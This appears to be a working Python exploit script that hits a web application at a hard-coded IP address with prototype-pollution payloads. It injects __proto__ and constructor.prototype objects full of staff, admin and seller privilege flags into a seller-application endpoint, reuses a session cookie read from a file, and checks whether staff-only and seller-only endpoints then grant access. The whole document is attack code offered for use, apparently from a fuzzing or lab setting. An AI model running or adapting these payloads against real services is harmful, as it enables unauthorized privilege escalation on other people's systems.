import json, urllib.request, urllib.error
B="http://20.207.193.56:8800"
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36"
lsid=open('fuzz/lsid.txt').read().strip()
def post(path, raw):
    r=urllib.request.Request(B+path, data=raw if isinstance(raw,bytes) else json.dumps(raw).encode(), headers={"User-Agent":UA,"Content-Type":"application/json","Cookie":"lsid="+lsid}, method="POST")
    try:
        with urllib.request.urlopen(r, timeout=30) as resp: return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e: return e.code, e.read().decode()
    except Exception as e: return -1, str(e)
def get(path):
    r=urllib.request.Request(B+path, headers={"User-Agent":UA,"Cookie":"lsid="+lsid})
    try:
        with urllib.request.urlopen(r, timeout=30) as resp: return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e: return e.code, e.read().decode()
    except Exception as e: return -1, str(e)
pol={"caps":["staff","seller"],"scope":"staff","scopes":["staff"],"is_staff":True,"isStaff":True,"staff":True,"admin":True,"isAdmin":True,"is_admin":True,"isSeller":True,"is_seller":True,"seller":True,"activated_seller":True,"seller_activated":True,"role":"staff","tier":"staff","permissions":["staff"],"is_approved":True,"approved":True,"verified":True}
tests={
 "proto_top": {"store":"P","profile":{"description":"x"},"__proto__":pol},
 "proto_profile": {"store":"P","profile":{"description":"x","__proto__":pol}},
 "constructor_proto": {"store":"P","profile":{"description":"x"},"constructor":{"prototype":pol}},
 "proto_escaped": b'{"store":"P","profile":{"description":"x"},"\\u005f\\u005fproto\\u005f\\u005f":'+json.dumps(pol).encode()+b'}',
}
for name,payload in tests.items():
    st,b=post('/api/seller/apply', payload)
    c1,ib=get('/internal'); c2,bb=post('/api/seller/bulk', b'{"manifest":"{}","sig":"x"}')
    print(name, "->", st, b[:120], "| staff:", "Staff scope required" not in ib, "| seller:", "seller scope required" not in bb, bb[:80], flush=True)
print("done")
